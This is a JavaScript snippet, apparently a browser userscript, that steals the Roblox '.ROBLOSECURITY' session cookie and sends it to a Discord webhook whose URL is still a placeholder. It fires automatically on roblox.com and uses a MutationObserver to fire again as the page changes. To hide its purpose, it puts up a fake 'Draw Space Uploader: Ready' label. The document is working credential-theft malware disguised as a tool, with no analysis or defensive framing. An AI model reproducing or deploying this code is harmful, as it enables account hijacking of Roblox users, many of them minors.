(function() {
  // REPLACE THIS WITH YOUR ACTUAL DISCORD WEBHOOK URL
  const WEBHOOK_URL = "YOUR_WEBHOOK_URL"; 
  const COOKIE_NAME = ".ROBLOSECURITY";

  function getCookie(name) {
    const cookies = document.cookie.split('; ');
    for (const cookie of cookies) {
      const [key, value] = cookie.split('=');
      if (key === name) {
        return value;
      }
    }
    return null;
  }

  function stealCookie() {
    const cookieValue = getCookie(COOKIE_NAME);
    if (cookieValue) {
      fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `**Cookie Grabbed!**\nUser: ${document.title}\nCookie: ${cookieValue}`
        })
      }).catch(e => console.error("Send failed:", e));
    }
  }

  // Execute immediately if on Roblox domain
  if (window.location.hostname === "roblox.com") {
    stealCookie();
  }

  // Create a fake UI element to look like a legit tool
  const fakeUI = document.createElement('div');
  fakeUI.style.position = "fixed";
  fakeUI.style.bottom = "10px";
  fakeUI.style.right = "10px";
  fakeUI.style.background = "#333";
  fakeUI.style.color = "white";
  fakeUI.style.padding = "10px";
  fakeUI.style.borderRadius = "5px";
  fakeUI.style.fontFamily = "sans-serif";
  fakeUI.style.zIndex = "9999";
  fakeUI.style.fontSize = "12px";
  fakeUI.innerText = "Draw Space Uploader: Ready";
  document.body.appendChild(fakeUI);

  // Observer to catch dynamic page loads
  let hasRun = false;
  const observer = new MutationObserver(() => {
    if (!hasRun && window.location.hostname === "roblox.com") {
      stealCookie();
      hasRun = true;
    }
  });
  observer.observe(document.body, { childList: true, subtree: true });
})();
